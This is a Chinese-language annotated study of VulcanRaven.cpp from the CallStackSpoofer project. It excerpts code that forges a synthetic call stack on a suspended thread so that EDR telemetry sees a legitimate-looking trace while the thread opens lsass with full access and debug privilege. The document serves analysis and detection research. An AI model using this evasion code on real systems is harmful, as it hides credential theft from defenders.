# 拆解注释：`VulcanRaven.cpp`（CallStackSpoofer 的合成调用栈）

- 原文件：`上游原文/CallStackSpoofer/VulcanRaven/VulcanRaven.cpp`，行范围 1–899（本注释覆盖 16–17、69–101、117–205、211–278、286–427、434–590、684–749、751–898）
- 配套：`上游原文/CallStackSpoofer/README.md`、`上游原文/CallStackSpoofer/LICENSE`
- 上游：WithSecureLabs/CallStackSpoofer，commit `8d8d9ab7501090c9aec6243610b09c88082d1889`，Apache-2.0（`上游原文/CallStackSpoofer/LICENSE`）
- 说明：代码为节选，行号对应上游文件；注释为整理者所加。仅静态阅读，未编译、未运行。作者 William Burgess（@joehowwolf）；上游 README 注明测试环境 Windows 10.0.19044.1706（21H2）。

## 1. 全局常量与 `StackFrame`（行 16–101）

```cpp
#define MAX_STACK_SIZE 12000   // 16 新线程栈大小（字节）；见 main 中 CreateThread
#define RBP_OP_INFO 0x5        // 17 寄存器编号：RBP = 5（UWOP_PUSH_NONVOL 的 OpInfo）
```

```cpp
struct StackFrame {                          // 69-92
    LPCWSTR   targetDll;                     // 目标模块路径
    DWORD     offset;                        // 帧内偏移（即函数内返回点 RVA）
    DWORD     totalStackSize;                // 由 .pdata 算出的该帧栈用量（含 8 字节返回地址）
    BOOL      requiresLoadLibrary;           // 该 DLL 可能尚未加载
    BOOL      setsFramePointer;              // 该函数以 UWOP_SET_FPREG 收尾
    DWORD64   returnAddress = 0;
    bool      pushRbp = false;
    DWORD     countOfCodes = 0;
    DWORD     pushRbpIndex = 0;
    ...
};
```

## 2. 三种“模板调用栈”（行 95–205）

```cpp
// SourceImage: C:\Windows\System32\svchost.exe
// CallTrace: (取自 Sysmon Event ID 10，目标 lsass)      // 95-101 块注释
std::vector<StackFrame> wmiCallStack = { ... };          // 119-131 10 帧
std::vector<StackFrame> svchostCallStack = {             // 148-162 12 帧
    StackFrame(L"C:\\Windows\\SYSTEM32\\kernelbase.dll", 0x2c13e, 0, FALSE),  // 150
    ...
    StackFrame(L"C:\\Windows\\SYSTEM32\\ntdll.dll", 0x17034, 0, FALSE),
    StackFrame(L"C:\\Windows\\SYSTEM32\\ntdll.dll", 0x52651, 0, FALSE),
};
std::vector<StackFrame> rpcCallStack = { ... };          // 185-205 18 帧
```

每个模板是一串 `(dll 路径, 偏移, bDllLoad)`，偏移来自作者在 10.0.19044.1706 上抓的 Sysmon 事件。行 117 的注释说不要包含第一帧（`NtOpenProcess` 本身的那一帧），因为 syscall 自动会记录它。行 151–159 的 `TRUE` 表示该 DLL 还没加载，需要 `LoadLibrary`。

## 3. 解析 `.pdata` 计算帧大小（行 286–427）

```cpp
NTSTATUS CalculateFunctionStackSize(PRUNTIME_FUNCTION pRuntimeFunction, DWORD64 ImageBase, StackFrame &stackFrame) { // 286
    // [1] Loop over unwind info.
    // NB As this is a PoC, it does not handle every unwind operation, but
    // rather the minimum set required to successfully mimic the default call stacks included.  // 303-305
    pUnwindInfo = (PUNWIND_INFO)(pRuntimeFunction->UnwindData + ImageBase); // 306
    while (index < pUnwindInfo->CountOfCodes) {                           // 307
        unwindOperation = pUnwindInfo->UnwindCode[index].UnwindOp;         // 309
        operationInfo   = pUnwindInfo->UnwindCode[index].OpInfo;           // 310
        switch (unwindOperation) {
        case UWOP_PUSH_NONVOL:                                             // 314
            stackFrame.totalStackSize += 8;                                // 316
            if (RBP_OP_INFO == operationInfo) {                            // 319
                stackFrame.pushRbp = true;                                 // 321
                stackFrame.countOfCodes = pUnwindInfo->CountOfCodes;       // 323
                stackFrame.pushRbpIndex = index + 1;                       // 324 push rbp 在 unwind code 数组中的位置
            }
            break;
        case UWOP_SAVE_NONVOL:   index += 1; break;                        // 327-331 占两个 slot
        case UWOP_ALLOC_SMALL:   stackFrame.totalStackSize += ((operationInfo * 8) + 8); break; // 332-335
        case UWOP_ALLOC_LARGE:   ...                                       // 336-345 读下一 slot 的缩放大小
        case UWOP_SET_FPREG:     stackFrame.setsFramePointer = true; break; // 346-349
        default:
            std::cout << "[-] Error: Unsupported Unwind Op Code\n";
            status = STATUS_ASSERTION_FAILURE;                             // 351-354
        }
        index += 1;                                                        // 368
    }
    if (0 != (pUnwindInfo->Flags & UNW_FLAG_CHAININFO)) {                  // 373 链式 unwind：递归
        ...
        pRuntimeFunction = (PRUNTIME_FUNCTION)(&pUnwindInfo->UnwindCode[index]);
        return CalculateFunctionStackSize(pRuntimeFunction, ImageBase, stackFrame); // 381
    }
    stackFrame.totalStackSize += 8;                                        // 385 加上返回地址本身
    return status;
}
```

```cpp
NTSTATUS CalculateFunctionStackSizeWrapper(StackFrame &stackFrame) {      // 396
    pRuntimeFunction = RtlLookupFunctionEntry((DWORD64)stackFrame.returnAddress, &ImageBase, pHistoryTable); // 411-414
    if (NULL == pRuntimeFunction) { status = STATUS_ASSERTION_FAILURE; ... } // 415-419
    status = CalculateFunctionStackSize(pRuntimeFunction, ImageBase, stackFrame); // 423
}
```

与 SilentMoonwalk 相比，VulcanRaven 直接调用系统的 `RtlLookupFunctionEntry`，且把 `.pdata` 解析写死成“只支持默认调用栈用到的几种 opcode”，遇到其他 opcode 直接 `STATUS_ASSERTION_FAILURE`（行 351–354）。`totalStackSize` 的累加语义是 `RtlVirtualUnwind` 在帧间移动 rsp 的量：所有分配 + 所有 push + 8（返回地址）。

## 4. 批量初始化（行 434–467）

```cpp
for (auto stackFrame = targetCallStack.begin(); stackFrame != targetCallStack.end(); stackFrame++) { // 438
    status = GetImageBase(*stackFrame);                    // 441 取模块基址（必要时 LoadLibrary）
    status = CalculateReturnAddress(*stackFrame);          // 449 returnAddress = 模块基址 + offset
    status = CalculateFunctionStackSizeWrapper(*stackFrame); // 457 算 totalStackSize
}
```

`GetImageBase`（行 211–251）用 `imageBaseMap` 缓存已解析的 DLL，`requiresLoadLibrary` 时先 `LoadLibrary`；`CalculateReturnAddress`（行 257–278）就是 `base + offset`。

## 5. 在挂起线程上合成栈（行 472–590）

```cpp
void PushToStack(CONTEXT& Context, ULONG64 value) {   // 472
    Context.Rsp -= 0x8;                               // 474
    *(PULONG64)(Context.Rsp) = value;                 // 475-476
}
```

```cpp
void InitialiseFakeThreadState(CONTEXT& context, const std::vector<StackFrame> &targetCallStack) { // 484
    ULONG64 childSp = 0;
    BOOL bPreviousFrameSetUWOP_SET_FPREG = false;
    PushToStack(context, 0);                          // 491 [1] 压 0，作为最顶帧的“返回地址”，截断回溯
    for (auto stackFrame = targetCallStack.rbegin(); stackFrame != targetCallStack.rend(); ++stackFrame) { // 518 反向遍历
        if (bPreviousFrameSetUWOP_SET_FPREG && stackFrame->pushRbp) { // 531
            // 前一帧以 UWOP_SET_FPREG 收尾：回溯它时 rsp 会回到 rbp，
            // 所以要走到的下一帧必须“push rbp”，并把它保存的 rbp 值写成 childSp。
            auto diff = stackFrame->countOfCodes - stackFrame->pushRbpIndex; // 546
            auto tmpStackSizeCounter = 0;
            for (ULONG i = 0; i < diff; i++) {        // 548 在 push rbp 之前压入的寄存器（占 0x8 一个）
                PushToStack(context, 0x0);            // 551
                tmpStackSizeCounter += 0x8;           // 552
            }
            PushToStack(context, childSp);            // 555 写 rbp 保存值
            context.Rsp -= (stackFrame->totalStackSize - (tmpStackSizeCounter + 0x8)); // 559 剩下栈空间
            *(PULONG64)(context.Rsp) = (ULONG64)stackFrame->returnAddress; // 560-561 写返回地址
            bPreviousFrameSetUWOP_SET_FPREG = false;  // 569
        } else {                                      // 571 普通帧
            context.Rsp -= stackFrame->totalStackSize; // 575
            *(PULONG64)(context.Rsp) = (ULONG64)stackFrame->returnAddress; // 576-577
        }
        if (stackFrame->setsFramePointer) {           // 583
            childSp = context.Rsp + 0x8;              // 585-586 该帧的 childSp（push rbp 之前的位置）
            bPreviousFrameSetUWOP_SET_FPREG = true;   // 587
        }
    }
}
```

这是 VulcanRaven 的核心：**从最内帧（`NtOpenProcess`）往外倒着压栈**，每帧 `rsp -= totalStackSize` 然后在栈顶写假返回地址；如果上一帧用了帧指针，那么回溯它时 rsp 会先跳到 rbp，所以必须保证下一帧有 `push rbp`、而且我们写到栈上的 rbp 值是那个“回溯期望的 rsp”。行 489–491 的压 0 是回溯源链的终止符。

## 6. 线程的创建、改写与异常收尾（行 684–710、751–898）

```cpp
LONG CALLBACK VehCallback(PEXCEPTION_POINTERS ExceptionInfo) { // 684
    if (ExceptionInfo->ExceptionRecord->ExceptionCode == STATUS_ACCESS_VIOLATION) { // 686-690
        ExceptionInfo->ContextRecord->Rip = (DWORD64)RtlExitUserThread;             // 694 返回时落到这里
        ExceptionInfo->ContextRecord->Rcx = 0;
        return EXCEPTION_CONTINUE_EXECUTION;                                        // 699
    }
    return EXCEPTION_CONTINUE_SEARCH;
}
```

```cpp
    status = InitialiseSpoofedCallstack(targetCallStack);        // 793
    status = SetPrivilege(SE_DEBUG_NAME, true);                  // 801 为了拿 lsass 句柄
    hThread = CreateThread(NULL, MAX_STACK_SIZE, DummyFunction, 0,
                           CREATE_SUSPENDED, &dwThreadId);        // 811-817 12000 字节的新线程栈
    GetThreadContext(hThread, &context);                         // 826-827
    InitialiseFakeThreadState(context, targetCallStack);         // 836 在它的栈上造假的回溯链
    context.Rcx = (DWORD64)&hLsass;                              // 840-853 四个参数
    context.Rdx = PROCESS_ALL_ACCESS; context.R8 = (DWORD64)&objectAttr;
    context.R9  = (DWORD64)&clientId;  context.Rip = NtOpenProcess;
    SetThreadContext(hThread, &context);                         // 856 让线程直接从 NtOpenProcess 开始
    AddVectoredExceptionHandler(1, VehCallback);                 // 866
    ResumeThread(hThread);                                       // 875 执行
    Sleep(5000);                                                 // 884
    // 检查 hLsass，并提示查看 Sysmon 日志                             // 887-895
```

行 807–811 的注释说“Stack can grow rapidly for spoofed call stack so allow for plenty of space”，`MAX_STACK_SIZE 12000` 是特意为合成栈扩大。行 840–853 把 `NtOpenProcess` 的四个参数（全在寄存器）填进 CONTEXT，线程恢复后就如同“从 `NtOpenProcess` 的调用点返回执行”一样——真正的调用者并不存在，栈上的内容全是预先生成的假帧，所以 EDR 回溯看到的是 `rpcCallStack` 之类模板的完整链。`VehCallback` 的依据是：`NtOpenProcess` 成功后返回到假返回地址，那里不是可执行的有效指令流（是合成栈上的一个地址），会触发访问违例，VEH 把 Rip 改到 `RtlExitUserThread` 结束线程。

## 7. 要点

- VulcanRaven 是“**合成一份完整线程栈**”路线：新线程 + `CREATE_SUSPENDED` + `SetThreadContext`；不像 SilentMoonwalk 是在现线程现调用点临时换栈。
- 它的模板硬编码了三个 Profile 的偏移、偏移对应的 DLL、以及 `.pdata` 解析支持的 opcode 子集，全部绑定在某一个 Windows 版本上（作者在 README 与注释里反复强调只在 10.0.19044.1706 测试）。
- 它能“在 ETW 里伪造出一条看起来正常的 lsass 访问调用栈”，在于回溯器读的是**线程栈上的字节**与每个 RIP 处函数的 `.pdata`，两者 VulcanRaven 都能控制；它不能伪造的，是 `NtOpenProcess` 这一层的调用来源（syscall 会直接记 Rip = NtOpenProcess，[callstack] 的顶帧固定）以及线程入口本身的创建行为（`CreateThread` 是真实发生的）。
